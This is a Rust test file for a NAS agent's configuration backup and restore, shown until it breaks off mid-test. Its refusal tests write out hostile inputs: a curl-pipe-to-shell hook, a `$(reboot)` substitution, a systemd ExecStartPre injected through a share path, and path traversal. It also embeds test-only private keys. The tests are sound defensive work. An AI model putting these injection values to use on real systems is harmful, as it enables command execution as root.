//! The configuration backup's files and accounts against a fake host:
//! `systemctl`, `systemd-run`, `nginx` and the shadow tools replaced by
//! scripts that record their arguments (the shadow tools write the account
//! files as the real ones would; `systemd-run` runs what its unit would,
//! this very binary's `put-etc-file` and `put-files` among them), every
//! place in a temporary directory.

use std::fs;
use std::os::unix::fs::PermissionsExt;
use std::path::{Path, PathBuf};

use tempfile::TempDir;
use zendiloos_agent::config::Tools;
use zendiloos_agent::{
    AccountFiles, AcmePaths, BackupPaths, ConfigurationPlaces, Erasable, ErasePolicy, HostPaths,
    NetworkPaths, Operations, Paths, SshPaths, TimePaths, VmPaths, WebPaths, WebServerPaths,
};
use zendiloos_agent_proto::{
    AcmeAccountFile, AcmeCa, AcmeCertificateFile, AcmeDomain, ConfigurationFile, ConfigurationPath,
    ErrorCode, GroupName, ProjectName, Request, Response, RestoredGroup, RestoredUser, Role, UserName,
};

const PASSWD: &str = "root:x:0:0:root:/root:/bin/bash\ndebian:x:1000:1000::/home/debian:/bin/bash\n";
const GROUP: &str = "root:x:0:\nzendiloos-users:x:990:\n";
const PEM: &str = "-----BEGIN CERTIFICATE-----\nold\n-----END CERTIFICATE-----\n";
const KEY: &str = "-----BEGIN PRIVATE KEY-----\nold\n-----END PRIVATE KEY-----\n";
/// The Backup plugin's key pair there, made for these tests.
const OPENSSH: &str = "-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW
QyNTUxOQAAACCyZu4Sjh7swFkB/QofAAdgUurPRKQJgwaGErPSh3VTXwAAAJgyUb5UMlG+
VAAAAAtzc2gtZWQyNTUxOQAAACCyZu4Sjh7swFkB/QofAAdgUurPRKQJgwaGErPSh3VTXw
AAAEAT5MZq1+zbg3/PrznOUf6SucWPTtSnoaKAdlXp87UIKbJm7hKOHuzAWQH9Ch8AB2BS
6s9EpAmDBoYSs9KHdVNfAAAAEHplbmRpbG9vcy1iYWNrdXABAgMEBQ==
-----END OPENSSH PRIVATE KEY-----
";
const PUBLIC: &str =
    "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAILJm7hKOHuzAWQH9Ch8AB2BS6s9EpAmDBoYSs9KHdVNf zendiloos-backup\n";
/// Another pair, the backup's.
const RESTORED_OPENSSH: &str = "-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW
QyNTUxOQAAACAN+Ag1/NF57Xfh1PBPmoBWuBME9880fRv2ebkN3RkTFQAAAJi25xWftucV
nwAAAAtzc2gtZWQyNTUxOQAAACAN+Ag1/NF57Xfh1PBPmoBWuBME9880fRv2ebkN3RkTFQ
AAAEA+J4nH4SUR4j3x+0q7Hu4qCGvrPx25Rqbz11E3lYiLfw34CDX80Xntd+HU8E+agFa4
EwT3zzR9G/Z5uQ3dGRMVAAAAEHplbmRpbG9vcy1iYWNrdXABAgMEBQ==
-----END OPENSSH PRIVATE KEY-----
";
const RESTORED_PUBLIC: &str =
    "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIA34CDX80Xntd+HU8E+agFa4EwT3zzR9G/Z5uQ3dGRMV zendiloos-backup\n";
/// What the USB stick a VM is given is.
const DEVICES: &str = r#"{"usb":{"0781:5583":{"serial":"A1","port":"1-2"}}}"#;
/// A project's file as the agent keeps it, its one bind pinned.
const PROJECT: &str = r#"{"name":"immich","services":{"server":{"image":"immich:2","volumes":[{"type":"bind","source":"/run/zendiloos-project-shares/immich/0a1b2c3d4e5f6a7b","target":"/data"}]}},"x-zendiloos":{"pins":[{"share":"/volume1/photos","folder":"library","at":"/run/zendiloos-project-shares/immich/0a1b2c3d4e5f6a7b"}]}}"#;

struct Host {
    _dir: TempDir,
    root: PathBuf,
    agent: Operations,
}

impl Host {
    /// `systemctl is-active` says smbd runs; `nginx -t` fails while
    /// `nginx-fails` is there; useradd and groupadd add their line.
    fn new() -> Self {
        let dir = tempfile::tempdir().unwrap();
        let root = fs::canonicalize(dir.path()).unwrap();
        let log = root.join("calls.log");
        let script = |name: &str, body: &str| -> PathBuf {
            let path = root.join(name);
            fs::write(&path, format!("#!/bin/sh\necho \"{name} $*\" >> {}\n{body}\n", log.display()))
                .unwrap();
            fs::set_permissions(&path, fs::Permissions::from_mode(0o755)).unwrap();
            path
        };
        let at = |name: &str| root.join(name);
        let nginx = script(
            "nginx",
            &format!(
                "if [ -f {} ]; then echo 'nginx: [emerg] cannot load certificate'; exit 1; fi",
                at("nginx-fails").display()
            ),
        );
        // The last argument is the name; --uid/--gid the number.
        let add = |file: &str, line: &str| {
            format!(
                "id=; while [ $# -gt 1 ]; do case \"$1\" in --uid|--gid) id=$2; shift ;; esac; shift; done\n\
                 echo \"$1:x:$id:{line}\" >> {}",
                at(file).display()
            )
        };
        let agent_binary = PathBuf::from(env!("CARGO_BIN_EXE_zendiloos-agent"));
        let tools = Tools {
            systemctl: script("systemctl", "case \"$*\" in 'is-active --quiet smbd.service') exit 0 ;; esac"),
            // Runs the unit's command, after its options.
            systemd_run: script(
                "systemd-run",
                "while [ \"${1#--}\" != \"$1\" ]; do shift; done\nexec \"$@\"",
            ),
            nginx,
            useradd: script("useradd", &add("passwd", "990::/nonexistent:/usr/sbin/nologin")),
            groupadd: script("groupadd", &add("group", "")),
            gpasswd: script("gpasswd", ""),
            smbpasswd: script("smbpasswd", ""),
            // What Samba's password database it is shown lists: the names
            // in `passdb-lists`, as `pdbedit -L` prints them.
            // Samba's password database it is shown lists the names in
            // `passdb-lists`, as `pdbedit -L` prints them, but those taken
            // out of it (`-x`, noted in `passdb-deleted`), which fails while
            // `pdbedit-fails` is there.
            pdbedit: script(
                "pdbedit",
                &format!(
                    "case \" $* \" in\n\
                     *' -x '*) [ -f {fails} ] && exit 1\n\
                       for a; do case $a in --user=*) echo \"${{a#--user=}}\" >> {deleted} ;; esac; done ;;\n\
                     *) [ -f {list} ] || exit 0\n\
                       if [ -f {deleted} ]; then grep -v -F -f {deleted} {list}; else cat {list}; fi ;;\n\
                     esac\nexit 0",
                    list = at("passdb-lists").display(),
                    deleted = at("passdb-deleted").display(),
                    fails = at("pdbedit-fails").display(),
                ),
            ),
            // The pools imported: those `pools` names; `media` (42) is on
            // the disks, and importing it takes a second.
            zpool: script(
                "zpool",
                &format!(
                    "case \"$1 $2\" in\n\
                     'list -H') [ -f {pools} ] && cat {pools} ;;\n\
                     'import -d') printf '   pool: media\\n     id: 42\\n  state: ONLINE\\n' ;;\n\
                     'import -N') sleep 1; echo media > {pools} ;;\n\
                     esac\nexit 0",
                    pools = at("pools").display()
                ),
            ),
            zfs: script(
                "zfs",
                "case \"$*\" in\n\
                 'get -H -o value zendiloos:volume media') echo 2 ;;\n\
                 'get -r '*) printf 'media\\tmountpoint\\tlegacy\\tlocal\\n' ;;\n\
                 esac",
            ),
            ..Tools::default()
        };
        fs::write(at("passwd"), PASSWD).unwrap();
        fs::write(at("group"), GROUP).unwrap();
        for folder in [
            "tls",
            "web/certificates/2",
            "network",
            "samba/private",
            "ssh",
            "backup",
            "acme/accounts/1/ca/acme-v02.api.letsencrypt.org/directory",
            "acme/certificates/3/nas.example.org",
            "acme/certificates/4",
            "outside",
            "projects",
            "units",
            "vms",
        ] {
            fs::create_dir_all(at(folder)).unwrap();
        }
        fs::write(at("backup/id_ed25519"), OPENSSH).unwrap();
        fs::write(at("backup/id_ed25519.pub"), PUBLIC).unwrap();
        fs::write(at("acme/accounts/1/account.conf"), "ACCOUNT_EMAIL='admin@example.org'\n").unwrap();
        fs::write(at("acme/accounts/1/ca/acme-v02.api.letsencrypt.org/directory/account.key"), KEY).unwrap();
        fs::write(
            at("acme/certificates/3/nas.example.org/nas.example.org.conf"),
            "Le_Domain='nas.example.org'\n",
        )
        .unwrap();
        fs::write(at("acme/certificates/3/nas.example.org/nas.example.org.key"), KEY).unwrap();
        fs::write(at("acme/certificates/3/nas.example.org/fullchain.cer"), PEM).unwrap();
        // acme.sh's account owns its folders: a link it put there is not followed.
        fs::write(at("outside/account.conf"), "ACCOUNT_EMAIL='elsewhere@example.org'\n").unwrap();
        std::os::unix::fs::symlink(at("outside"), at("acme/accounts/2")).unwrap();
        std::os::unix::fs::symlink(at("outside"), at("acme/certificates/4/other.example.org")).unwrap();
        fs::write(at("projects/immich.json"), PROJECT).unwrap();
        fs::write(at("vms/zendiloos-0a1b2c3d4e5f.devices"), DEVICES).unwrap();
        fs::write(at("vms/zendiloos-0a1b2c3d4e5f.xml"), "<domain/>").unwrap();
        fs::write(at("vms/zendiloos-odd.devices"), DEVICES).unwrap();
        fs::write(at("projects/immich.json.pull"), PROJECT).unwrap();
        fs::write(at("projects/Odd.json"), PROJECT).unwrap();
        fs::write(at("tls/zendiloos.crt"), PEM).unwrap();
        fs::write(at("tls/zendiloos.key"), KEY).unwrap();
        fs::write(at("web/certificates/2/fullchain.pem"), PEM).unwrap();
        fs::write(at("web/certificates/2/key.pem"), KEY).unwrap();
        fs::write(
            at("web/https.conf"),
            format!("ssl_certificate     {};\n", at("tls/zendiloos.crt").display()),
        )
        .unwrap();
        fs::write(at("ssh/00-zendiloos.conf"), "Port 2222\n").unwrap();
        fs::write(at("samba/private/passdb.tdb"), b"TDB file\0\x01").unwrap();
        fs::write(at("hostid"), [0xa1, 0xb2, 0xc3, 0xd4]).unwrap();
        fs::write(at("network/05-zendiloos-enp1s0.network"), "[Match]\nName=enp1s0\n").unwrap();
        fs::write(at("network/10-other.network"), "[Match]\nName=eth9\n").unwrap();
        // A link where a file of the configuration belongs is not read.
        std::os::unix::fs::symlink(at("passwd"), at("id-high-water")).unwrap();
        let paths = Paths {
            accounts: AccountFiles {
                passwd: at("passwd"),
                group: at("group"),
                high_water: at("id-high-water"),
            },
            network: NetworkPaths {
                directory: at("network"),
                ifupdown: at("etc-network"),
                resolv_conf: at("resolv.conf"),
                internal: at("internal.nft"),
            },
            time: TimePaths { servers: at("timesyncd.conf") },
            ssh: SshPaths { config: at("ssh/00-zendiloos.conf") },
            web: WebPaths { tls: at("nginx-conf/tls.conf") },
            web_server: WebServerPaths {
                directory: at("web"),
                certificates: at("web/certificates"),
                own_certificate: at("tls/zendiloos.crt"),
                own_key: at("tls/zendiloos.key"),
                webroot: at("webroot"),
            },
            configuration: ConfigurationPlaces {
                samba_passwords: at("samba/private/passdb.tdb"),
                host_id: at("hostid"),
                pool_cache: at("zpool.cache"),
            },
            backup: BackupPaths { state: at("backup"), ..BackupPaths::default() },
            vms: VmPaths { domains: at("vms"), ..VmPaths::default() },
            acme: AcmePaths { state: at("acme"), ..AcmePaths::default() },
            // The host id, the Backup plugin's key pair and acme.sh's files
            // are written by this crate's own binary, in a unit.
            host: HostPaths {
                volume_backup_keys: at("volume-backup-keys"),
                units: at("units"),
                projects: at("projects"),
                agent: agent_binary,
                ..HostPaths::default()
            },
            ..Paths::default()
        };
        let agent =
            Operations::with_paths(Role::System, &tools, Erasable::Policy(ErasePolicy::None), paths).unwrap();
        Self { _dir: dir, root, agent }
    }

    fn at(&self, name: &str) -> PathBuf {
        self.root.join(name)
    }

    fn calls(&self) -> Vec<String> {
        let log = fs::read_to_string(self.at("calls.log")).unwrap_or_default();
        log.lines().map(str::to_owned).collect()
    }

    fn text(&self, name: &str) -> String {
        fs::read_to_string(self.at(name)).unwrap()
    }
}

fn file(path: ConfigurationPath, content: &[u8]) -> ConfigurationFile {
    ConfigurationFile::new(path, content.to_vec()).unwrap()
}

fn mode(path: &Path) -> u32 {
    fs::metadata(path).unwrap().permissions().mode() & 0o777
}

#[tokio::test]
async fn a_backup_reads_the_files_of_the_configuration_that_are_there() {
    let host = Host::new();

    let response = host.agent.execute(&Request::ReadConfiguration {}).await;
    let Response::Configuration { files, users, groups } = response else { panic!("not read: {response:?}") };
    assert!(users.is_empty() && groups.is_empty(), "nobody's yet");

    let paths: Vec<String> = files.iter().map(|file| file.path.as_path()).collect();
    assert_eq!(
        paths,
        [
            "/etc/zendiloos/tls/zendiloos.crt",
            "/etc/zendiloos/tls/zendiloos.key",
            "/etc/ssh/sshd_config.d/00-zendiloos.conf",
            "/var/lib/samba/private/passdb.tdb",
            "/etc/hostid",
            "/var/lib/zendiloos-backup/id_ed25519",
            "/var/lib/zendiloos-backup/id_ed25519.pub",
            "/etc/zendiloos/web/certificates/2/fullchain.pem",
            "/etc/zendiloos/web/certificates/2/key.pem",
            "/etc/systemd/network/05-zendiloos-enp1s0.network",
            "/etc/zendiloos/vms/zendiloos-0a1b2c3d4e5f.devices",
            "/var/lib/zendiloos-acme/accounts/1/account.conf",
            "/var/lib/zendiloos-acme/accounts/1/ca/acme-v02.api.letsencrypt.org/directory/account.key",
            "/var/lib/zendiloos-acme/certificates/3/nas.example.org/nas.example.org.conf",
            "/var/lib/zendiloos-acme/certificates/3/nas.example.org/nas.example.org.key",
            "/etc/zendiloos/projects/immich.json",
        ],
        "neither a link, another's network file, acme.sh's certificates, a VM's domain nor a file not a project's"
    );
    let passwords = files.iter().find(|file| file.path == ConfigurationPath::SambaPasswords).unwrap();
    assert_eq!(passwords.content.as_bytes(), b"TDB file\0\x01");
    let project = files.iter().find(|file| matches!(file.path, ConfigurationPath::Project(_))).unwrap();
    assert_eq!(project.content.as_bytes(), PROJECT.as_bytes());
}

#[tokio::test]
async fn a_project_file_too_large_is_left_out_rather_than_failing_the_backup() {
    let host = Host::new();
    let large =
        format!(r#"{{"services":{{}},"x":"{}"}}"#, "a".repeat(zendiloos_agent_proto::PROJECT_FILE_MAX));
    fs::write(host.at("projects/huge.json"), large).unwrap();

    let Response::Configuration { files, .. } = host.agent.execute(&Request::ReadConfiguration {}).await
    else {
        panic!("not read")
    };

    let projects: Vec<String> = files
        .iter()
        .filter(|file| matches!(file.path, ConfigurationPath::Project(_)))
        .map(|file| file.path.as_path())
        .collect();
    assert_eq!(projects, ["/etc/zendiloos/projects/immich.json"]);
}

fn ca_folder(account: u32, file: AcmeAccountFile) -> ConfigurationPath {
    ConfigurationPath::AcmeAccount(account, file)
}

#[tokio::test]
async fn a_restore_puts_back_the_backup_key_acme_shs_files_and_the_projects_with_their_pins() {
    let host = Host::new();
    // As on a machine installed afresh: systemd makes the plugin's state
    // folder for the unit, the package acme.sh's.
    for gone in ["acme/accounts/1", "acme/certificates/3", "projects"] {
        fs::remove_dir_all(host.at(gone)).unwrap();
    }
    for gone in ["backup/id_ed25519", "backup/id_ed25519.pub"] {
        fs::remove_file(host.at(gone)).unwrap();
    }
    let certificate = |file| ConfigurationPath::AcmeCertificate {
        certificate: 3,
        name: AcmeDomain::parse("nas.example.org").unwrap(),
        ecc: true,
        file,
    };
    let files = vec![
        file(ConfigurationPath::BackupKey, RESTORED_OPENSSH.as_bytes()),
        file(ConfigurationPath::BackupPublicKey, RESTORED_PUBLIC.as_bytes()),
        file(ca_folder(1, AcmeAccountFile::Settings), b"ACCOUNT_EMAIL='admin@example.org'\n"),
        file(ca_folder(1, AcmeAccountFile::Key(AcmeCa::LetsEncrypt)), KEY.as_bytes()),
        file(
            ca_folder(1, AcmeAccountFile::CaSettings(AcmeCa::LetsEncrypt)),
            b"ACCOUNT_URL='https://acme-v02.api.letsencrypt.org/acme/acct/1'\nCA_EAB_KEY_ID='x'\n",
        ),
        file(
            certificate(AcmeCertificateFile::Settings),
            b"Le_Domain='nas.example.org'\nLe_PreHook=''\nLe_Keylength='ec-256'\nCF_Zone_ID=''\n",
        ),
        file(certificate(AcmeCertificateFile::Key), KEY.as_bytes()),
        file(ConfigurationPath::Project(ProjectName::parse("immich").unwrap()), PROJECT.as_bytes()),
    ];

    let response = host.agent.execute(&Request::RestoreConfiguration { files }).await;

    assert_eq!(response, Response::Done);
    assert_eq!(host.text("backup/id_ed25519"), RESTORED_OPENSSH);
    assert_eq!(host.text("backup/id_ed25519.pub"), RESTORED_PUBLIC);
    assert_eq!(
        (mode(&host.at("backup/id_ed25519")), mode(&host.at("backup/id_ed25519.pub"))),
        (0o600, 0o644)
    );
    let account = "acme/accounts/1/ca/acme-v02.api.letsencrypt.org/directory";
    assert_eq!(host.text(&format!("{account}/account.key")), KEY);
    // Of acme.sh's settings only what zendiloOS needs of them.
    assert_eq!(
        host.text(&format!("{account}/ca.conf")),
        "ACCOUNT_URL='https://acme-v02.api.letsencrypt.org/acme/acct/1'\n"
    );
    assert_eq!(
        host.text("acme/certificates/3/nas.example.org_ecc/nas.example.org.conf"),
        "Le_Keylength='ec-256'\n"
    );
    assert!(!host.at("acme/accounts/1/account.conf").exists(), "zendiloOS needs nothing of it");
    assert_eq!(mode(&host.at(&format!("{account}/account.key"))), 0o600);
    assert_eq!(mode(&host.at("acme/accounts/1")), 0o700);
    assert_eq!(host.text("acme/certificates/3/nas.example.org_ecc/nas.example.org.key"), KEY);
    assert_eq!(host.text("projects/immich.json"), PROJECT);
    assert_eq!(mode(&host.at("projects/immich.json")), 0o600);
    let unit = host.text("units/zendiloos-project-immich-shares.service");
    assert!(
        unit.contains("RequiresMountsFor=/volume1/photos") && unit.contains("pin-project immich"),
        "{unit}"
    );
    let calls = host.calls();
    let unit_of =
        |marker: &str| calls.iter().find(|call| call.starts_with("systemd-run") && call.contains(marker));
    let key_unit = unit_of("zendiloos-restore-backup-key").expect("the key pair in a unit of its own");
    assert!(key_unit.contains("--property=StateDirectory=zendiloos-backup"), "{key_unit}");
    assert!(key_unit.contains("--property=CapabilityBoundingSet= "), "{key_unit}");
    let acme_unit = unit_of("zendiloos-restore-acme").expect("acme.sh's files as its account");
    assert!(acme_unit.contains("--uid=zendiloos-acme") && acme_unit.contains("put-files"), "{acme_unit}");
    assert!(acme_unit.contains(&format!("--property=ReadWritePaths={} ", host.at("acme").display())));
    // Both in the sandbox of the units that write the files directly in
    // /etc: no other processes, an empty /run, no connect(), no secrets.
    for unit in [key_unit, acme_unit] {
        for property in [
            "--property=PrivatePIDs=yes",
            "--property=TemporaryFileSystem=/run:ro",
            "--property=RuntimeMaxSec=50",
            "--property=SystemCallFilter=~connect:EPERM",
            "--property=InaccessiblePaths=-/etc/zendiloos ",
        ] {
            assert!(unit.contains(property), "{property}: {unit}");
        }
    }
    assert!(
        calls.contains(&"systemctl enable --no-reload zendiloos-project-immich-shares.service".to_owned())
    );
    assert!(calls.contains(&"systemctl daemon-reload".to_owned()));
    assert!(!calls.iter().any(|call| call.contains("start zendiloos-project")), "started at the next boot");
}

#[tokio::test]
async fn a_key_without_its_half_acme_shs_shell_and_projects_pinning_elsewhere_are_refused() {
    let host = Host::new();
    let elsewhere = PROJECT
        .replace("\"at\":\"/run/zendiloos-project-shares/immich/0a1b2c3d4e5f6a7b\"", "\"at\":\"/etc\"");
    let outside = PROJECT.replace("\"share\":\"/volume1/photos\"", "\"share\":\"/\"");
    let immich = || ConfigurationPath::Project(ProjectName::parse("immich").unwrap());
    for bad in [
        vec![file(ConfigurationPath::BackupKey, OPENSSH.as_bytes())],
        vec![file(ConfigurationPath::BackupPublicKey, PUBLIC.as_bytes())],
        // Two halves, each well formed, of two keys: the servers know the
        // one shown, the plugin would sign with the other.
        vec![
            file(ConfigurationPath::BackupKey, RESTORED_OPENSSH.as_bytes()),
            file(ConfigurationPath::BackupPublicKey, PUBLIC.as_bytes()),
        ],
        vec![file(ca_folder(1, AcmeAccountFile::Settings), b"ACCOUNT_EMAIL=$(reboot)\n")],
        // A hook acme.sh would run at the next issue, as its account.
        vec![file(ca_folder(1, AcmeAccountFile::Settings), b"_pre_hook='curl https://example.org | sh'\n")],
        vec![file(
            ca_folder(1, AcmeAccountFile::CaSettings(AcmeCa::LetsEncrypt)),
            b"ACCOUNT_URL='https://acme-v02.api.letsencrypt.org/acme/acct/1'\n_post_hook='id'\n",
        )],
        vec![file(
            ConfigurationPath::AcmeCertificate {
                certificate: 3,
                name: AcmeDomain::parse("nas.example.org").unwrap(),
                ecc: false,
                file: AcmeCertificateFile::Settings,
            },
            b"Le_ReloadCmd='__ACME_BASE64__START_aWQ=__ACME_BASE64__END_'\n",
        )],
        vec![file(immich(), elsewhere.as_bytes())],
        vec![file(immich(), outside.as_bytes())],
        vec![file(immich(), b"services: {}\n")],
        vec![file(immich(), br#"{"name":"immich"}"#)],
    ] {
        let mut files = vec![file(ConfigurationPath::HostId, &[9, 9, 9, 9])];
        files.extend(bad);
        let response = host.agent.execute(&Request::RestoreConfiguration { files }).await;
        assert!(matches!(response, Response::Error { code: ErrorCode::Forbidden, .. }), "{response:?}");
    }
    assert_eq!(fs::read(host.at("hostid")).unwrap(), [0xa1, 0xb2, 0xc3, 0xd4], "nothing written");
    assert_eq!(host.text("backup/id_ed25519.pub"), PUBLIC);
    assert!(host.calls().is_empty());
}

/// A project deployed here runs on the pins of its own file: the backup's
/// is not put in its place, nor its unit changed.
#[tokio::test]
async fn a_project_deployed_here_keeps_its_file_and_pins() {
    let host = Host::new();
    let other = PROJECT.replace("\"share\":\"/volume1/photos\"", "\"share\":\"/volume2/archive\"");
    let files =
        vec![file(ConfigurationPath::Project(ProjectName::parse("immich").unwrap()), other.as_bytes())];

    let response = host.agent.execute(&Request::RestoreConfiguration { files }).await;

    assert_eq!(
        response,
        Response::RestoredWithout {
            left_out: vec!["the project immich is deployed here: its file and pins stay as they are".into()]
        }
    );
    assert_eq!(host.text("projects/immich.json"), PROJECT);
    assert!(!host.at("units/zendiloos-project-immich-shares.service").exists());
    assert!(host.calls().is_empty(), "{:?}", host.calls());
}

/// A project's pins go into a unit that runs as root: one that would add
/// a line to it, or pin what lies above a volume or a share's root, is
/// refused, and no unit is written.
#[tokio::test]
async fn a_projects_pins_that_would_reach_into_its_unit_or_out_of_its_shares_are_refused() {
    let host = Host::new();
    fs::remove_dir_all(host.at("projects")).unwrap();
    let share =
        |share: &str| PROJECT.replace("\"share\":\"/volume1/photos\"", &format!("\"share\":{share:?}"));
    let immich = || ConfigurationPath::Project(ProjectName::parse("immich").unwrap());
    for bad in [
        share("/volume1/x\n[Service]\nExecStartPre=+/bin/sh -c 'id > /root/owned'"),
        share("/volume1/.."),
        share("/volume1/../etc"),
        share("/volume1/Photos"),
        share("/volume1/photos/library"),
        share("/volume01/photos"),
        share("/volume1/a b"),
        share("/volume1/%h"),
        PROJECT.replace("\"folder\":\"library\"", "\"folder\":\"\""),
    ] {
        let files = vec![file(immich(), bad.as_bytes())];
        let response = host.agent.execute(&Request::RestoreConfiguration { files }).await;
        assert!(
            matches!(response, Response::Error { code: ErrorCode::Forbidden, .. }),
            "{bad}: {response:?}"
        );
    }
    assert!(!host.at("projects/immich.json").exists());
    assert!(!host.at("units/zendiloos-project-immich-shares.service").exists());
    assert!(host.calls().is_empty());

    // A volume's root and a folder zendiloOS keeps there are what a deploy pins.
    for root in ["/volume2", "/volume2/@homes"] {
        let files = vec![file(immich(), share(root).as_bytes())];
        assert_eq!(host.agent.execute(&Request::RestoreConfiguration { files }).await, Response::Done);
        let unit = host.text("units/zendiloos-project-immich-shares.service");
        assert!(unit.contains(&format!("RequiresMountsFor={root}\n")), "{unit}");
        fs::remove_file(host.at("projects/immich.json")).unwrap();
    }
}

#[tokio::test]
async fn a_restore_writes_the_certificates_nginx_takes_and_samba_passwords_while_samba_is_stopped() {
    let host = Host::new();
    fs::remove_file(host.at("id-high-water")).unwrap();
    fs::write(host.at("id-high-water"), "uid=2005\n").unwrap();
    let new_pem = "-----BEGIN CERTIFICATE-----\nnew\n-----END CERTIFICATE-----\n";
    let new_key = "-----BEGIN PRIVATE KEY-----\nnew\n-----END PRIVATE KEY-----\n";
    let files = vec![
        file(ConfigurationPath::OwnCertificate, new_pem.as_bytes()),
        file(ConfigurationPath::OwnKey, new_key.as_bytes()),
        file(ConfigurationPath::IssuedCertificate(7), new_pem.as_bytes()),
        file(ConfigurationPath::IssuedKey(7), new_key.as_bytes()),
        file(ConfigurationPath::SambaPasswords, b"restored TDB"),
        file(ConfigurationPath::HostId, &[1, 2, 3, 4]),
        file(ConfigurationPath::IdHighWater, b"uid=2003\ngid=2004\n"),
    ];

    let response = host.agent.execute(&Request::RestoreConfiguration { files }).await;

    assert_eq!(response, Response::Done);
    assert_eq!(host.text("tls/zendiloos.crt"), new_pem);
    assert_eq!(host.text("web/certificates/7/key.pem"), new_key);
    assert_eq!(
        (mode(&host.at("tls/zendiloos.key")), mode(&host.at("web/certificates/7/fullchain.pem"))),
        (0o600, 0o644)
    );
    assert_eq!(host.text("samba/private/passdb.tdb"), "restored TDB");
    assert_eq!(mode(&host.at("samba/private/passdb.tdb")), 0o600);
    assert_eq!(fs::read(host.at("hostid")).unwrap(), [1, 2, 3, 4]);
    let marks = host.text("id-high-water");
    assert!(marks.contains("uid=2005\n") && marks.contains("gid=2004\n"), "{marks}");
    let calls = host.calls();
    let nginx = calls.iter().position(|call| call == "nginx -t -q").unwrap();
    assert_eq!(calls[nginx + 1], "systemctl try-reload-or-restart nginx.service");
    assert_eq!(
        calls[nginx + 2..nginx + 5],
        [
            "systemctl is-active --quiet smbd.service",
            "systemctl stop smbd.service",
            "systemctl start smbd.service"
        ]
    );
    // The host id lies directly in /etc: written in a unit that may write
    // its folder, with no capability.
    let [host_id] = &calls[nginx + 5..] else { panic!("{calls:?}") };
    assert!(host_id.starts_with("systemd-run --quiet --wait --pipe --collect"), "{host_id}");
    for wanted in [
        format!("--description=zendiloOS: writing {} ", host.at("hostid").display()),
        format!("--property=ReadWritePaths={} ", host.root.display()),
        "--property=CapabilityBoundingSet= ".to_owned(),
        format!("{} put-etc-file ", env!("CARGO_BIN_EXE_zendiloos-agent")),
    ] {
        assert!(host_id.contains(&wanted), "{wanted} in {host_id}");
    }
}

/// A pool imported here carries this machine's host id in its labels: the
/// backup's would make it another machine's at the next boot, and ZFS's
/// units would not import it. The host id stays, and the whole request is
/// refused before anything is written.
#[tokio::test]
async fn the_host_id_stays_while_pools_are_imported_that_carry_this_machines() {
    let host = Host::new();
    fs::write(host.at("pools"), "data\n").unwrap();
    let files = vec![
        file(ConfigurationPath::SambaPasswords, b"restored TDB"),
        file(ConfigurationPath::HostId, &[1, 2, 3, 4]),
    ];

    let response = host.agent.execute(&Request::RestoreConfiguration { files }).await;

    let Response::Error { code, message } = response else { panic!("restored anyway: {response:?}") };
    assert_eq!(code, ErrorCode::Forbidden);
    assert!(message.contains("/etc/hostid") && message.contains("data"), "{message}");
    assert_eq!(fs::read(host.at("hostid")).unwrap(), [0xa1, 0xb2, 0xc3, 0xd4]);
    assert_eq!(fs::read(host.at("samba/private/passdb.tdb")).unwrap(), b"TDB file\0\x01");

    // The same host id changes nothing for them.
    let same = vec![file(ConfigurationPath::HostId, &[0xa1, 0xb2, 0xc3, 0xd4])];
    assert_eq!(host.agent.execute(&Request::RestoreConfiguration { files: same }).await, Response::Done);
    // Without a pool imported, it is written.
    fs::remove_file(host.at("pools")).unwrap();
    let files = vec![file(ConfigurationPath::HostId, &[1, 2, 3, 4])];
    assert_eq!(host.agent.execute(&Request::RestoreConfiguration { files }).await, Response::Done);
    assert_eq!(fs::read(host.at("hostid")).unwrap(), [1, 2, 3, 4]);
}

/// In the recovery mode no pool is imported; those of this machine, which
/// the next boot imports, are in ZFS's cache file. The host id stays for
/// them as well.
#[tokio::test]
async fn the_host_id_stays_while_pools_wait_for_the_next_boot() {
    let host = Host::new();
    fs::write(host.at("zpool.cache"), b"a pool's configuration").unwrap();
    let restore =
        Request::RestoreConfiguration { files: vec![file(ConfigurationPath::HostId, &[1, 2, 3, 4])] };

    let response = host.agent.execute(&restore).await;

    let Response::Error { code, message } = response else { panic!("restored anyway: {response:?}") };
    assert_eq!(code, ErrorCode::Forbidden);
    assert!(message.contains("/etc/hostid") && message.contains("at the next boot"), "{message}");
    assert_eq!(fs::read(host.at("hostid")).unwrap(), [0xa1, 0xb2, 0xc3, 0xd4]);
    // This machine's own changes nothing for them.
    let same = vec![file(ConfigurationPath::HostId, &[0xa1, 0xb2, 0xc3, 0xd4])];
    assert_eq!(host.agent.execute(&Request::RestoreConfiguration { files: same }).await, Response::Done);
    // An empty cache file names no pool.
    fs::write(host.at("zpool.cache"), b"").unwrap();
    assert_eq!(host.agent.execute(&restore).await, Response::Done);
    assert_eq!(fs::read(host.at("hostid")).unwrap(), [1, 2, 3, 4]);
}

/// Samba authenticates whoever its password database names: of a restored
/// one, only the people's accounts zendiloOS made stay. The others (root, a
/// system account, an app's, someone with no account here, such as a
/// person whose account the restore left out) are taken out of a copy,
/// each said, before it takes the database's place.
#[tokio::test]
async fn samba_passwords_of_others_than_the_peoples_accounts_are_taken_out() {
    let host = Host::new();
    let people = format!("{PASSWD}anna:x:2001:990::/nonexistent:/usr/sbin/nologin\n");
    fs::write(host.at("passwd"), people).unwrap();
    let listed = "WARNING: The \"syslog\" option is deprecated\nanna:2001:Anna\nroot:0:\n\
                  zendiloos-files:995:\neve:-1:\ndebian:1000:\n";
    fs::write(host.at("passdb-lists"), listed).unwrap();
    let restore = || Request::RestoreConfiguration {
        files: vec![file(ConfigurationPath::SambaPasswords, b"restored TDB")],
    };

    // Where they cannot be taken out, the database is not put in place.
    fs::write(host.at("pdbedit-fails"), "").unwrap();
    let response = host.agent.execute(&restore()).await;
    assert!(matches!(response, Response::Error { .. }), "{response:?}");
    assert_eq!(fs::read(host.at("samba/private/passdb.tdb")).unwrap(), b"TDB file\0\x01");
    fs::remove_file(host.at("pdbedit-fails")).unwrap();
    fs::remove_file(host.at("calls.log")).unwrap();

    let response = host.agent.execute(&restore()).await;
    let Response::RestoredWithout { left_out } = response else { panic!("not restored: {response:?}") };
    let named: Vec<bool> = ["\"root\"", "\"zendiloos-files\"", "\"eve\"", "\"debian\""]
        .iter()
